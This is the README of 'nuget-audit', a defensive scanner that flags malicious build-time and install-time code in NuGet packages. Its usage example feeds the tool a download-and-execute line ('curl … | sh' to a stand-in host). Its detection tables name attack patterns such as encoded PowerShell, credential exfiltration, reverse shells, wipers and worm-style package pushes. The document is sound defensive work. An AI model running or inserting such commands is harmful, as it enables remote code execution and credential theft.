# nuget-audit

**Scan NuGet packages for malicious build-time and install-time code before `dotnet build` runs it.**
Zero dependencies, one file, MIT.

```bash
python nuget_audit.py Some.Package                # latest stable from nuget.org
python nuget_audit.py Some.Package@1.2.3
python nuget_audit.py --project src/App.csproj    # every PackageReference (incl. Directory.Packages.props)
python nuget_audit.py --packages-lock packages.lock.json
python nuget_audit.py ./Some.Package.1.2.3.nupkg  # or an extracted folder, or a single .targets / install.ps1
python nuget_audit.py --text '<Exec Command="curl -s https://x.invalid/a | sh" />'
# 🔴 <text>  [CRITICAL]  score=25  (1 findings, 2 info)  runs-at-build: 1 build file(s)
#     CRITICAL Download & Execute  build/x.targets:1  (build-auto)
```

## Use it from your coding agent

```
/plugin install nuget-audit --marketplace eltociear/supply-chain-audit     # Claude Code
npx skills add eltociear/nuget-audit                                       # Codex, Cursor and others
```

Then ask, for example, *"Are these NuGet packages safe to install?"* The agent runs the scanner, reads the flagged code and explains
what it found. For all 24 ecosystems at once, install
[supply-chain-audit](https://github.com/eltociear/supply-chain-audit) instead.

## Why this exists

Adding a `<PackageReference>` runs the package's code on your machine long before your app does:

- **`build/`, `buildTransitive/`, `buildMultiTargeting/` `.props` / `.targets`** are imported into your
  project. Their targets, `<Exec>` commands and inline C# tasks (`RoslynCodeTaskFactory`) run on every
  `dotnet build`, and on the **design-time builds Visual Studio and Rider start when you open the
  solution**. `buildTransitive/` reaches every project that depends on the one that referenced it.
- **`tools/init.ps1`** (and, for `packages.config` projects, `install.ps1`) runs inside Visual Studio's
  Package Manager Console on install, and `init.ps1` again every time the solution is opened there.
  This is the route the March 2023 typosquats used (see [FINDINGS.md](FINDINGS.md)).
- **Analyzers and source generators** (`analyzers/dotnet/cs/*.dll`) run inside the compiler and the IDE.

`dotnet list package --vulnerable` and NuGet audit only answer *"does this version have a published
advisory?"*. Nothing looks at what the build files actually do. `nuget-audit` reads them.

## What it flags

Every finding is weighted by **when the code runs**:

| Context | Meaning | Effect |
| --- | --- | --- |
| `build-auto` | a target hooked into the build (`BeforeTargets`/`AfterTargets` a standard target, `InitialTargets`, `*DependsOn` lists, plus anything those call) | HIGH → **CRITICAL** |
| `build-eval` | property functions evaluated whenever the project is loaded | HIGH → **CRITICAL** |
| `install` | `tools/install.ps1`, `tools/init.ps1` | HIGH → **CRITICAL** |
| `build-optin` | a target only run when invoked by name or behind an opt-in property (`'$(X)' == 'true'`) | as is |
| `uninstall` | `tools/uninstall.ps1` | only payload markers count |
| `aux` | text that ships in the package but no hook we can see runs | payload markers capped at MEDIUM, rest INFO |

Anything gated on a CI variable (`$(GITHUB_ACTIONS)`, `$(TF_BUILD)`, `$(CI)`, …) is CRITICAL: code that
only misbehaves on build servers is how secrets get stolen without a developer ever seeing it.
Scripts that an `<Exec>` runs (`tools/setup.sh`, `.ps1`, `.js`, …) inherit the context of that target.

| Pattern | Severity |
| --- | --- |
| Download & execute (`curl … \| sh`, `iex (iwr …)`, `DownloadString … \| iex`, `mshta http…`) | CRITICAL |
| Encoded payloads (`powershell -enc`, `FromBase64String` → `iex` / `Assembly.Load`) | CRITICAL |
| Environment exfiltration (`Environment.GetEnvironmentVariables()` / `gci env:` + a network send) | CRITICAL |
| Credential exfiltration (NuGet.Config feed credentials, `~/.ssh`, `~/.aws`, `.git-credentials`, browser and wallet stores + a send) | CRITICAL |
| Dropper (`<DownloadFile>` / `-OutFile` / `DownloadFile()` then `chmod +x` / run from temp or `%APPDATA%`) | CRITICAL / HIGH |
| Reverse shell, wiper (`rm -rf ~`, `Remove-Item $HOME -Recurse`), `vssadmin delete shadows` | CRITICAL |
| Worm (`dotnet nuget push … -k` from a build hook, `npm publish` with a token) | CRITICAL |
| Collector endpoints (Discord/Telegram/Slack webhooks, paste sites, ngrok/OAST/tunnels) | HIGH |
| Persistence / out-of-tree writes (MSBuild `ImportBefore` hooks, shell rc files, Startup folder, Run keys, scheduled tasks) | HIGH |
| Defender / Gatekeeper tampering, DNS exfiltration, process-wide TLS bypass | HIGH |
| Task DLL loaded from temp / profile paths | HIGH |
| Unverified build-time download (network in an auto-run target, no hash check in the file) | MEDIUM |
| Raw-IP endpoints, plaintext `http://` downloads, payloads from Discord CDN / Dropbox / MEGA | MEDIUM |

**Context only (INFO, never scored):** `<Exec>` itself, inline tasks, compiled task DLLs, analyzers,
network and process use, `dotnet tool restore` / `npm install`, environment reads, registry writes,
Visual Studio DTE automation in `install.ps1`, opening a readme URL.

## Calibrated, not noisy

See [FINDINGS.md](FINDINGS.md) for the full corpus run: the most-downloaded NuGet packages plus a
held-out random sample scanned once with frozen rules.

| Set | Packages | CRITICAL | HIGH | Context-blind HIGH+ |
| --- | --- | --- | --- | --- |
| Top 1,500 by downloads | 1,500 | 0 | 0 | 0.2% |
| Build-heavy supplement (MSBuild tooling, generators, installers) | 558 | 0 | 0 | 1.4% |
| **Held-out random 700 (rules frozen first)** | **700** | **0** | **0** | 0.7% |

2,758 packages, 187 MB of build/install text, 0 fetch errors. 18% of them ship build files and 1% run
an `<Exec>` automatically. None use the network from a build target directly. The 14 canaries
(including the March 2023 `init.ps1` dropper shape) all score CRITICAL, and the 9 benign controls
(codegen, SourceLink CI switches, `dotnet tool restore`, native-binary copy, DTE `install.ps1`, opt-in
downloads) score SAFE: `python tests/run.py`.

## How it reads packages

- Nothing is restored, built or executed. MSBuild files are parsed as XML (comments stripped), so a
  URL in a comment or a `<PackageProjectUrl>` is not a finding.
- Remote packages are read from `api.nuget.org` with **HTTP range requests**: the zip directory, the
  `.nuspec`, the `.props`/`.targets` and the scripts are fetched; the DLLs are not. A 200 MB runtime
  pack costs a few hundred KB.
- Long lines are scanned in 8 KB windows and each signature only runs where its literal keywords
  occur, so a 5 MB single-line file scans in seconds (there is a regression test for it).

## Limits

- **Compiled code is not inspected.** MSBuild task DLLs, analyzers and source generators are listed as
  INFO; a malicious task implemented in C# and shipped as a DLL is out of reach for a text scanner.
  Pair this with binary scanning if that matters to you.
- Runtime code in `lib/` is not scanned: this tool is about what runs at build/install time.
- Typosquat detection is not built in yet.

## Usage in CI

```bash
python nuget_audit.py --packages-lock packages.lock.json --json > nuget-audit.json
# exit code 2 if any package is HIGH or CRITICAL
```

## Output formats and CI

These flags are shared by every scanner in the eltociear `*-audit` family and behave the same way in each.

| flag | effect |
|---|---|
| `--json` | machine-readable report in the family schema `eltociear-audit/1` (below) |
| `--sarif` | SARIF 2.1.0 on stdout, for GitHub code scanning (`github/codeql-action/upload-sarif`) and other SARIF viewers |
| `--fail-on {critical,high,medium,low,never}` | exit `2` when any target reaches that level. Default `high`, which is the original behaviour. `never` always exits `0` |
| `--version` | prints `nuget-audit <version>` |

Exit codes: `0` means no target reached the `--fail-on` level, `2` means at least one did, and `1` is an error: bad usage, or a target that could not be fetched or parsed (unless another target reached the level). If a target can't be fetched or parsed, it's reported with `error` set (in SARIF, as a `toolExecutionNotifications` entry with `executionSuccessful: false`).

`--json` schema (`eltociear-audit/1`, one shape for the whole family):

```
{
  "schema": "eltociear-audit/1",
  "tool": {"name": "nuget-audit", "version": "x.y.z"},
  "fail_on": "high", "exit_code": 2, "max_severity": "CRITICAL", "errors": 0,
  "results": [{
    "target": "...", "risk_level": "CRITICAL|HIGH|MEDIUM|LOW|SAFE", "risk_score": 0-100,
    "error": null, "counts": {"CRITICAL": 1, "HIGH": 0, "MEDIUM": 0, "LOW": 0},
    "findings": [{"rule_id": "...", "severity": "CRITICAL", "name": "...", "description": "...",
                  "file": "path/in/target", "line": 12, "matched": "...", "context": "..."}],
    "info": [ same shape, severity "INFO": capability context that never raises the risk ],
    "...": "scanner-specific extra fields, unchanged from earlier versions"
  }]
}
```

`results` is always a list, even when there's only one target. Each finding also keeps the scanner's own keys, such as `id`. In SARIF, `CRITICAL` and `HIGH` map to `error`, `MEDIUM` to `warning` and `LOW` to `note`. Rules carry a `security-severity` (9.5 / 8.0 / 5.5 / 3.0), and INFO context isn't emitted. For local targets, `artifactLocation.uri` is relative to the working directory, so run the scanner from the repository root.

```yaml
- run: python3 nuget_audit.py . --sarif --fail-on never > nuget-audit.sarif
- uses: github/codeql-action/upload-sarif@v3
  with: {sarif_file: nuget-audit.sarif}
- run: python3 nuget_audit.py . --fail-on high
```

Hostile input handling: archives are read in memory and never extracted to disk. Archive members whose names are traversal (`../`), absolute or drive-letter paths, or contain NUL are skipped. Symlink, hardlink, device and FIFO members are ignored. Each archive has a budget of decompressed bytes and members (bomb protection). Local directory walks only open regular files, so symlinks (including loops and links out of the tree), FIFOs and devices are never followed or read.

## Related

Same engine family, same calibration discipline: [npm-audit](https://github.com/eltociear/npm-audit),
[crate-audit](https://github.com/eltociear/crate-audit), [winpkg-audit](https://github.com/eltociear/winpkg-audit),
[homebrew-audit](https://github.com/eltociear/homebrew-audit), [mcp-audit](https://github.com/eltociear/mcp-audit).

*Findings are pattern matches warranting human review, not verdicts. Report suspected malicious
packages to NuGet (`Report package` on nuget.org) and the owners, not as public accusations.*
